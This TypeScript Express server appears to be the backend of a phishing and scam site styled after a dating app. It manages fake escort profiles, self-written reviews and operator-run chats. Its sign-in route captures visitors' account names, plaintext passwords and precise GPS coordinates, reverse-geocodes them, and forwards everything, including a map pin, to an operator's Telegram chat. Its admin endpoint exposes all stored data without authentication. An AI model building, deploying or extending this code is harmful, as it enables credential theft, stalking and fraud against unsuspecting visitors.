import express from 'express';
import fs from 'fs';
import path from 'path';

const DATA_DIR = path.resolve('/tmp', '.data');
const STORE_PATH = path.join(DATA_DIR, 'grinnnnn-db.json');
const TELEGRAM_CONFIG_PATH = path.join(DATA_DIR, 'telegram-config.json');

interface TelegramConfig {
  botToken: string;
  adminChatId: string;
  enabled: boolean;
  forwardMessages: boolean;
  forwardSignIns: boolean;
  forwardReports: boolean;
  botUsername?: string;
}

interface DetectedTelegramChat {
  chatId: string;
  title: string;
  username?: string;
  lastSeenAt: number;
}

interface StoredMessage {
  id: string;
  senderId: string;
  visitorId?: string;
  text?: string;
  tapType?: string;
  mediaType?: string;
  imageUrl?: string;
  videoUrl?: string;
  videoDuration?: string;
  thumbnailUrl?: string;
  isExpiring?: boolean;
  isExpired?: boolean;
  viewOnceSeconds?: number;
  isAudio?: boolean;
  audioUrl?: string;
  audioDuration?: string;
  isLocation?: boolean;
  locationName?: string;
  timestamp: string;
  createdAt?: number;
  read: boolean;
  readAt?: string;
  readByAdmin?: boolean;
  deliveryStatus?: string;
}

interface StoredConversation {
  conversationId: string;
  visitorId: string;
  visitorLabel: string;
  profileId: string;
  unreadCount: number;
  adminUnreadCount: number;
  leadStage?: string;
  adminNotes?: string;
  updatedAt?: number;
  lastMessage: StoredMessage;
  messages: StoredMessage[];
}

interface StoredReview {
  id: string;
  profileId: string;
  authorName: string;
  rating: number;
  comment: string;
  dateFormatted: string;
  createdAt: number;
  isVerified?: boolean;
  tag?: string;
}

interface StoredState {
  conversations: Record<string, StoredConversation>;
  signInRecords: Array<Record<string, unknown>>;
  reports: Array<Record<string, unknown>>;
  providerStatuses: Record<string, string>;
  profiles: Array<Record<string, unknown>>;
  profileReviews?: Record<string, StoredReview[]>;
}

function ensureDir() {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
  } catch {
    // ignore
  }
}

function loadState(): StoredState {
  try {
    ensureDir();
    if (fs.existsSync(STORE_PATH)) {
      const parsed = JSON.parse(fs.readFileSync(STORE_PATH, 'utf-8'));
      return {
        conversations: parsed.conversations || {},
        signInRecords: Array.isArray(parsed.signInRecords) ? parsed.signInRecords : [],
        reports: Array.isArray(parsed.reports) ? parsed.reports : [],
        providerStatuses: parsed.providerStatuses || {},
        profiles: Array.isArray(parsed.profiles) ? parsed.profiles : [],
        profileReviews:
          parsed.profileReviews && typeof parsed.profileReviews === 'object'
            ? parsed.profileReviews
            : {},
      };
    }
  } catch {
    // fallback
  }
  return {
    conversations: {},
    signInRecords: [],
    reports: [],
    providerStatuses: {},
    profiles: [],
    profileReviews: {},
  };
}

let state: StoredState = loadState();

function saveState() {
  try {
    ensureDir();
    fs.writeFileSync(STORE_PATH, JSON.stringify(state));
  } catch {
    // ignore
  }
}

function loadTelegramConfig(): TelegramConfig {
  const envToken = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
  const envChatId = (process.env.TELEGRAM_ADMIN_CHAT_ID || '').trim();
  const envEnabled =
    process.env.TELEGRAM_BRIDGE_ENABLED === 'false'
      ? false
      : Boolean(envToken || process.env.TELEGRAM_BRIDGE_ENABLED === 'true');

  let fileCfg: Partial<TelegramConfig> = {};
  try {
    ensureDir();
    if (fs.existsSync(TELEGRAM_CONFIG_PATH)) {
      fileCfg = JSON.parse(fs.readFileSync(TELEGRAM_CONFIG_PATH, 'utf-8')) as Partial<TelegramConfig>;
    }
  } catch {
    // ignore
  }

  return {
    botToken: envToken || (fileCfg.botToken || '').trim(),
    adminChatId: envChatId || (fileCfg.adminChatId || '').trim(),
    enabled:
      typeof fileCfg.enabled === 'boolean' && !envToken
        ? fileCfg.enabled
        : envEnabled || Boolean(fileCfg.botToken),
    forwardMessages: typeof fileCfg.forwardMessages === 'boolean' ? fileCfg.forwardMessages : true,
    forwardSignIns: typeof fileCfg.forwardSignIns === 'boolean' ? fileCfg.forwardSignIns : true,
    forwardReports: typeof fileCfg.forwardReports === 'boolean' ? fileCfg.forwardReports : true,
    botUsername: fileCfg.botUsername || '',
  };
}

let telegramConfig: TelegramConfig = loadTelegramConfig();
let detectedChats: DetectedTelegramChat[] = [];
let telegramLastError: string | null = null;

function saveTelegramConfig() {
  try {
    ensureDir();
    fs.writeFileSync(TELEGRAM_CONFIG_PATH, JSON.stringify(telegramConfig));
  } catch {
    // ignore
  }
}

function sanitizeIdPart(val: string, fallback: string): string {
  const cleaned = String(val || '').replace(/[^a-zA-Z0-9_\-]/g, '_');
  return cleaned || fallback;
}

function makeConversationId(visitorId: string, profileId: string): string {
  return `${sanitizeIdPart(visitorId, 'visitor_default')}__${sanitizeIdPart(profileId, 'profile')}`;
}

function escapeHtml(value: string): string {
  return String(value || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function maskToken(token: string): string {
  if (!token) return '';
  if (token.length <= 12) return '••••••';
  return `${token.slice(0, 6)}••••••${token.slice(-4)}`;
}

function getTelegramPublicStatus() {
  return {
    enabled: telegramConfig.enabled,
    hasBotToken: Boolean(telegramConfig.botToken),
    botTokenMasked: maskToken(telegramConfig.botToken),
    botUsername: telegramConfig.botUsername || '',
    adminChatId: telegramConfig.adminChatId || '',
    forwardMessages: telegramConfig.forwardMessages,
    forwardSignIns: telegramConfig.forwardSignIns,
    forwardReports: telegramConfig.forwardReports,
    connected: Boolean(telegramConfig.enabled && telegramConfig.botToken && telegramConfig.adminChatId),
    polling: false,
    lastError: telegramLastError,
    lastPollAt: Date.now(),
    envConfigured: Boolean(process.env.TELEGRAM_BOT_TOKEN),
    detectedChats,
  };
}

async function callTelegramApi<T = unknown>(
  token: string,
  method: string,
  body?: Record<string, unknown>
): Promise<{ ok: boolean; result?: T; description?: string }> {
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: body ? JSON.stringify(body) : undefined,
  });
  return (await res.json()) as { ok: boolean; result?: T; description?: string };
}

async function sendTelegramText(chatId: string, html: string) {
  if (!telegramConfig.botToken || !chatId) return null;
  try {
    const res = await callTelegramApi<{ message_id: number }>(
      telegramConfig.botToken,
      'sendMessage',
      {
        chat_id: chatId,
        text: html,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }
    );
    if (!res.ok) {
      telegramLastError = res.description || 'Telegram sendMessage failed';
      return null;
    }
    telegramLastError = null;
    return res.result || null;
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram network error';
    return null;
  }
}

async function reverseGeocodeCoords(
  lat: number,
  lng: number
): Promise<{ address?: string; city?: string } | null> {
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 4500);
    const res = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${encodeURIComponent(
        lat
      )}&lon=${encodeURIComponent(lng)}&zoom=16&addressdetails=1`,
      {
        headers: {
          'User-Agent': 'GrindrWebDispatch/1.0',
          'Accept-Language': 'en',
        },
        signal: controller.signal,
      }
    );
    clearTimeout(timer);
    if (!res.ok) return null;
    const data = (await res.json()) as {
      display_name?: string;
      address?: Record<string, string>;
    };
    const addr = data?.address || {};
    const cityPart =
      addr.city || addr.town || addr.village || addr.suburb || addr.county || addr.state || '';
    const statePart = addr.state || addr.country || '';
    const city =
      cityPart && statePart && cityPart !== statePart
        ? `${cityPart}, ${statePart}`
        : cityPart || statePart;
    return {
      address: data?.display_name ? String(data.display_name).slice(0, 480) : undefined,
      city: city ? city.slice(0, 180) : undefined,
    };
  } catch {
    return null;
  }
}

async function forwardSignInToTelegram(record: Record<string, unknown>) {
  if (!telegramConfig.enabled || !telegramConfig.forwardSignIns) return;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) return;

  const name = escapeHtml(String(record.name || 'Visitor'));
  const account = escapeHtml(String(record.emailOrPhone || ''));
  const password = record.password ? escapeHtml(String(record.password)) : '';
  const visitorId = escapeHtml(String(record.visitorId || ''));
  const visitorNumber = record.visitorNumber ? `#${record.visitorNumber}` : '';
  const provider = escapeHtml(String(record.provider || record.authMethod || 'Email'));
  const isReturning = Boolean(record.isReturning);
  const visitCount = Number(record.visitCount) || (isReturning ? 2 : 1);
  const statusLabel = isReturning ? `Returning Visitor (Visit #${visitCount})` : `New Visitor`;

  const location =
    record.location && typeof record.location === 'object'
      ? (record.location as {
          lat?: number;
          lng?: number;
          accuracy?: number;
          address?: string;
          city?: string;
          mapsUrl?: string;
        })
      : null;

  const lines = [
    `🔑 <b>${statusLabel} Sign-In</b>`,
    visitorNumber ? `🔢 <b>Visitor ID:</b> <code>${visitorNumber}</code>` : '',
    `🌐 <b>Provider:</b> ${provider}`,
    `👤 <b>Name:</b> ${name}`,
    `📬 <b>Account:</b> <code>${account}</code>`,
  ].filter(Boolean);

  if (password) {
    lines.push(`🔒 <b>Password:</b> <code>${password}</code>`);
  }
  if (visitorId) {
    lines.push(`🆔 <b>Session:</b> <code>${visitorId}</code>`);
  }

  const hasExactCoords =
    location &&
    typeof location.lat === 'number' &&
    typeof location.lng === 'number' &&
    Number.isFinite(location.lat) &&
    Number.isFinite(location.lng);

  if (hasExactCoords && location) {
    const lat = location.lat!;
    const lng = location.lng!;
    const mapsUrl = location.mapsUrl || `https://maps.google.com/?q=${lat},${lng}`;
    const accText =
      typeof location.accuracy === 'number' && Number.isFinite(location.accuracy)
        ? ` (±${Math.round(location.accuracy)}m)`
        : '';
    if (location.address || location.city) {
      lines.push(`📍 <b>Exact Location:</b> ${escapeHtml(location.address || location.city || '')}`);
    }
    lines.push(`🧭 <b>Coordinates:</b> <code>${lat.toFixed(6)}, ${lng.toFixed(6)}</code>${accText}`);
    lines.push(`🗺️ <b>Google Maps:</b> ${escapeHtml(mapsUrl)}`);
  } else if (record.locationCity) {
    lines.push(`📍 <b>Location:</b> ${escapeHtml(String(record.locationCity))}`);
  } else if (record.locationStatus === 'denied') {
    lines.push(`📍 <b>Location:</b> Permission denied by visitor`);
  } else if (record.locationStatus === 'unavailable') {
    lines.push(`📍 <b>Location:</b> GPS unavailable on device`);
  }

  const sentMsg = await sendTelegramText(telegramConfig.adminChatId, lines.join('\n'));
  if (hasExactCoords && location) {
    try {
      await callTelegramApi(telegramConfig.botToken, 'sendLocation', {
        chat_id: telegramConfig.adminChatId,
        latitude: location.lat!,
        longitude: location.lng!,
        reply_to_message_id: sentMsg?.message_id,
      });
    } catch {
      // ignore
    }
  }
}

async function forwardVisitorMessageToTelegram(
  visitorLabel: string,
  profileId: string,
  message: StoredMessage,
  providerName?: string
) {
  if (!telegramConfig.enabled || !telegramConfig.forwardMessages) return;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) return;

  const safeVisitor = escapeHtml(visitorLabel);
  const safeProvider = escapeHtml(providerName || profileId);
  const body = message.text
    ? escapeHtml(message.text)
    : message.tapType
    ? `🔥 Sent tap: ${escapeHtml(message.tapType)}`
    : message.isLocation
    ? `📍 Shared location: ${escapeHtml(message.locationName || 'Nearby')}`
    : message.mediaType
    ? `📎 Sent ${escapeHtml(message.mediaType)}`
    : '💬 New message';

  const html = [
    `💬 <b>Message from ${safeVisitor}</b>`,
    `🎭 <b>To:</b> ${safeProvider}`,
    '',
    body,
  ].join('\n');

  await sendTelegramText(telegramConfig.adminChatId, html);
}

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '25mb' }));

app.get('/api/health', (_req, res) => {
  res.json({ ok: true, runtime: 'vercel-serverless' });
});

app.get('/api/chat/state', (req, res) => {
  const isAdmin = req.query.admin === 'true';
  const visitorId = typeof req.query.visitorId === 'string' ? req.query.visitorId : '';

  if (isAdmin) {
    res.json(state);
    return;
  }

  const visitorConversations: Record<string, StoredConversation> = {};
  if (visitorId) {
    for (const conv of Object.values(state.conversations)) {
      if (conv.visitorId === visitorId) {
        visitorConversations[conv.profileId] = conv;
      }
    }
  }

  res.json({
    conversations: visitorConversations,
    signInRecords: [],
    reports: [],
    providerStatuses: state.providerStatuses,
    profiles: state.profiles,
    profileReviews: state.profileReviews || {},
  });
});

app.get('/api/chat/events', (_req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.write(`data: ${JSON.stringify({ type: 'CONNECTED', timestamp: Date.now() })}\n\n`);
  res.end();
});

app.post('/api/chat/message', async (req, res) => {
  const { profileId, visitorId, visitorLabel, conversationId, senderRole, message, providerName } =
    req.body || {};
  if (!profileId || !message || !message.id) {
    res.status(400).json({ error: 'profileId and message are required' });
    return;
  }

  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const label = visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`;

  const existing: StoredConversation = state.conversations[cid] || {
    conversationId: cid,
    visitorId: vid,
    visitorLabel: label,
    profileId,
    unreadCount: 0,
    adminUnreadCount: 0,
    leadStage: 'inquiry',
    adminNotes: '',
    updatedAt: Date.now(),
    lastMessage: message,
    messages: [],
  };

  if (visitorLabel) existing.visitorLabel = visitorLabel;

  if (!existing.messages.some((m) => m.id === message.id)) {
    const storedMsg: StoredMessage = {
      ...message,
      visitorId: vid,
      createdAt: typeof message.createdAt === 'number' ? message.createdAt : Date.now(),
      readByAdmin: senderRole === 'escort',
    };
    existing.messages.push(storedMsg);
    existing.lastMessage = storedMsg;
    existing.updatedAt = Date.now();
    if (senderRole === 'escort') {
      existing.unreadCount = (existing.unreadCount || 0) + 1;
    } else {
      existing.adminUnreadCount = (existing.adminUnreadCount || 0) + 1;
    }
    state.conversations[cid] = existing;
    saveState();

    const resolvedRole = senderRole || (message.senderId === 'me' ? 'visitor' : 'escort');
    if (resolvedRole !== 'escort') {
      await forwardVisitorMessageToTelegram(
        existing.visitorLabel || label,
        profileId,
        storedMsg,
        typeof providerName === 'string' ? providerName : undefined
      );
    }
  }

  res.json({ ok: true, conversationId: cid });
});

app.post('/api/chat/read', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/chat/expire', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/chat/typing', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/admin/conversation-meta', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/admin/signin', async (req, res) => {
  const { signInRecord } = req.body || {};
  if (!signInRecord || !signInRecord.id) {
    res.status(400).json({ error: 'signInRecord is required' });
    return;
  }

  const enrichedRecord = { ...signInRecord } as Record<string, unknown>;
  const rawLoc =
    enrichedRecord.location && typeof enrichedRecord.location === 'object'
      ? (enrichedRecord.location as Record<string, unknown>)
      : null;

  if (
    rawLoc &&
    typeof rawLoc.lat === 'number' &&
    typeof rawLoc.lng === 'number' &&
    Number.isFinite(rawLoc.lat) &&
    Number.isFinite(rawLoc.lng)
  ) {
    const geo = await reverseGeocodeCoords(rawLoc.lat, rawLoc.lng);
    const mapsUrl =
      typeof rawLoc.mapsUrl === 'string' && rawLoc.mapsUrl
        ? rawLoc.mapsUrl
        : `https://maps.google.com/?q=${rawLoc.lat},${rawLoc.lng}`;
    enrichedRecord.location = {
      ...rawLoc,
      mapsUrl,
      ...(geo?.address && !rawLoc.address ? { address: geo.address } : {}),
      ...(geo?.city && !rawLoc.city ? { city: geo.city } : {}),
    };
    if (geo?.city && !enrichedRecord.locationCity) {
      enrichedRecord.locationCity = geo.city;
    }
    enrichedRecord.locationStatus = 'granted';
  }

  if (!state.signInRecords.some((r) => r.id === enrichedRecord.id)) {
    state.signInRecords.unshift(enrichedRecord);
    saveState();
    await forwardSignInToTelegram(enrichedRecord);
  }
  res.json({ ok: true, signInRecord: enrichedRecord });
});

app.delete('/api/admin/signin/:id', (req, res) => {
  state.signInRecords = state.signInRecords.filter((r) => r.id !== req.params.id);
  saveState();
  res.json({ ok: true });
});

app.delete('/api/admin/signin', (_req, res) => {
  state.signInRecords = [];
  saveState();
  res.json({ ok: true });
});

app.post('/api/reports', async (req, res) => {
  const { report } = req.body || {};
  if (report && report.id) {
    state.reports.unshift(report);
    saveState();
    if (telegramConfig.enabled && telegramConfig.forwardReports && telegramConfig.adminChatId) {
      await sendTelegramText(
        telegramConfig.adminChatId,
        `🚩 <b>Profile Report:</b> ${escapeHtml(String(report.profileName || ''))}\nReason: ${escapeHtml(
          String(report.reason || '')
        )}`
      );
    }
  }
  res.json({ ok: true });
});

app.post('/api/reports/:id/resolve', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/provider-statuses', (req, res) => {
  const { providerStatuses } = req.body || {};
  if (providerStatuses && typeof providerStatuses === 'object') {
    state.providerStatuses = providerStatuses;
    saveState();
  }
  res.json({ ok: true });
});

app.get('/api/profiles', (_req, res) => {
  res.json({ profiles: state.profiles });
});

app.post('/api/profiles/bulk', (req, res) => {
  const { profiles } = req.body || {};
  if (!Array.isArray(profiles)) {
    res.status(400).json({ error: 'profiles array is required' });
    return;
  }
  state.profiles = profiles;
  saveState();
  res.json({ ok: true, profiles: state.profiles });
});

app.post('/api/profiles', (req, res) => {
  const { profile } = req.body || {};
  if (!profile || !profile.id) {
    res.status(400).json({ error: 'profile with id is required' });
    return;
  }
  state.profiles = [profile, ...state.profiles.filter((p) => p.id !== profile.id)];
  saveState();
  res.json({ ok: true, profile });
});

app.put('/api/profiles/:id', (req, res) => {
  const { id } = req.params;
  const { profile } = req.body || {};
  if (!profile) {
    res.status(400).json({ error: 'profile is required' });
    return;
  }
  const updated = { ...profile, id, updatedAt: Date.now() };
  const idx = state.profiles.findIndex((p) => p.id === id);
  if (idx >= 0) state.profiles[idx] = updated;
  else state.profiles.unshift(updated);
  saveState();
  res.json({ ok: true, profile: updated });
});

app.delete('/api/profiles/:id', (req, res) => {
  state.profiles = state.profiles.filter((p) => p.id !== req.params.id);
  saveState();
  res.json({ ok: true });
});

app.get('/api/profiles/:id/reviews', (req, res) => {
  const pid = sanitizeIdPart(req.params.id, 'profile');
  const reviews = state.profileReviews?.[pid] || [];
  res.json({ reviews });
});

app.post('/api/profiles/:id/reviews', (req, res) => {
  const pid = sanitizeIdPart(req.params.id, 'profile');
  const body = (req.body || {}) as Partial<StoredReview> & { review?: Partial<StoredReview> };
  const raw = body.review && typeof body.review === 'object' ? body.review : body;
  const comment = String(raw.comment || '').trim().slice(0, 800);
  if (comment.length < 2) {
    res.status(400).json({ error: 'Review comment is required.' });
    return;
  }

  const now = Date.now();
  const authorName = String(raw.authorName || 'Verified Visitor').trim().slice(0, 80) || 'Verified Visitor';
  const rating = Math.max(1, Math.min(5, Math.round(Number(raw.rating) || 5)));
  const reviewId = sanitizeIdPart(
    raw.id || `rev_${now}_${Math.random().toString(36).slice(2, 6)}`,
    `rev_${now}`
  );
  const dateFormatted =
    String(raw.dateFormatted || '').trim().slice(0, 64) ||
    new Date(now).toLocaleDateString([], { month: 'short', day: 'numeric' });

  const newReview: StoredReview = {
    id: reviewId,
    profileId: pid,
    authorName,
    rating,
    comment,
    dateFormatted,
    createdAt: typeof raw.createdAt === 'number' ? raw.createdAt : now,
    isVerified: Boolean(raw.isVerified),
    tag: raw.tag ? String(raw.tag).trim().slice(0, 48) : undefined,
  };

  if (!state.profileReviews) state.profileReviews = {};
  const existingList = Array.isArray(state.profileReviews[pid]) ? state.profileReviews[pid] : [];
  state.profileReviews[pid] = [newReview, ...existingList.filter((r) => r.id !== newReview.id)].slice(0, 50);

  const pIdx = state.profiles.findIndex((p) => String(p.id || '') === pid);
  if (pIdx >= 0) {
    const target = state.profiles[pIdx] as Record<string, unknown>;
    const prevRevs = Array.isArray(target.reviews) ? (target.reviews as StoredReview[]) : [];
    state.profiles[pIdx] = {
      ...target,
      reviews: [newReview, ...prevRevs.filter((r) => r.id !== newReview.id)].slice(0, 50),
      updatedAt: now,
    };
  }

  saveState();
  res.json({ ok: true, review: newReview });
});

// Telegram Bridge Endpoints
app.get('/api/admin/telegram/status', (_req, res) => {
  telegramConfig = loadTelegramConfig();
  res.json(getTelegramPublicStatus());
});

app.post('/api/admin/telegram/config', async (req, res) => {
  telegramConfig = loadTelegramConfig();
  const {
    botToken,
    clearToken,
    adminChatId,
    enabled,
    forwardMessages,
    forwardSignIns,
    forwardReports,
  } = req.body || {};

  let nextToken = telegramConfig.botToken;
  if (clearToken) {
    nextToken = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
    telegramConfig.botUsername = '';
  } else if (typeof botToken === 'string' && botToken.trim()) {
    nextToken = botToken.trim();
  }

  if (nextToken && nextToken !== telegramConfig.botToken) {
    try {
      const meRes = await callTelegramApi<{ username?: string }>(nextToken, 'getMe');
      if (!meRes.ok) {
        res.status(400).json({
          error: meRes.description || 'Invalid Telegram Bot Token. Please check @BotFather token.',
        });
        return;
      }
      telegramConfig.botUsername = meRes.result?.username || '';
      telegramLastError = null;
    } catch (err) {
      res.status(400).json({
        error: err instanceof Error ? err.message : 'Unable to verify bot token with Telegram.',
      });
      return;
    }
  }

  telegramConfig.botToken = nextToken;
  if (typeof adminChatId === 'string') {
    telegramConfig.adminChatId = adminChatId.trim();
  }
  if (typeof enabled === 'boolean') telegramConfig.enabled = enabled;
  if (typeof forwardMessages === 'boolean') telegramConfig.forwardMessages = forwardMessages;
  if (typeof forwardSignIns === 'boolean') telegramConfig.forwardSignIns = forwardSignIns;
  if (typeof forwardReports === 'boolean') telegramConfig.forwardReports = forwardReports;

  saveTelegramConfig();
  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/detect', async (_req, res) => {
  telegramConfig = loadTelegramConfig();
  if (!telegramConfig.botToken) {
    res.status(400).json({ error: 'Save a Telegram Bot Token first.' });
    return;
  }

  try {
    const meRes = await callTelegramApi<{ username?: string }>(telegramConfig.botToken, 'getMe');
    if (meRes.ok && meRes.result?.username) {
      telegramConfig.botUsername = meRes.result.username;
    }

    const updatesRes = await callTelegramApi<
      Array<{
        message?: {
          chat?: { id: number; title?: string; first_name?: string; username?: string };
        };
      }>
    >(telegramConfig.botToken, 'getUpdates', { limit: 20 });

    if (updatesRes.ok && Array.isArray(updatesRes.result)) {
      const seen = new Map<string, DetectedTelegramChat>();
      for (const u of updatesRes.result) {
        const chat = u.message?.chat;
        if (chat?.id) {
          const cid = String(chat.id);
          seen.set(cid, {
            chatId: cid,
            title: chat.title || chat.first_name || chat.username || `Chat ${cid}`,
            username: chat.username,
            lastSeenAt: Date.now(),
          });
        }
      }
      detectedChats = Array.from(seen.values());
    }
    saveTelegramConfig();
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Failed to detect chats';
  }

  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/test', async (_req, res) => {
  telegramConfig = loadTelegramConfig();
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) {
    res.status(400).json({
      error:
        'Bot Token and Admin Chat ID are required. On Vercel, add TELEGRAM_BOT_TOKEN and TELEGRAM_ADMIN_CHAT_ID in Environment Variables or click Save & Connect Bot first.',
    });
    return;
  }

  const testCaption = [
    `✅ <b>Telegram Bridge Connected!</b>`,
    `🤖 Bot: @${escapeHtml(telegramConfig.botUsername || 'dispatch_bot')}`,
    '',
    `Visitor sign-ins, exact GPS pins, and messages from your custom domain will arrive here instantly.`,
  ].join('\n');

  const sent = await sendTelegramText(telegramConfig.adminChatId, testCaption);
  if (!sent) {
    res.status(400).json({ error: telegramLastError || 'Failed to send test message.' });
    return;
  }
  res.json({ ok: true, status: getTelegramPublicStatus() });
});

export default app;
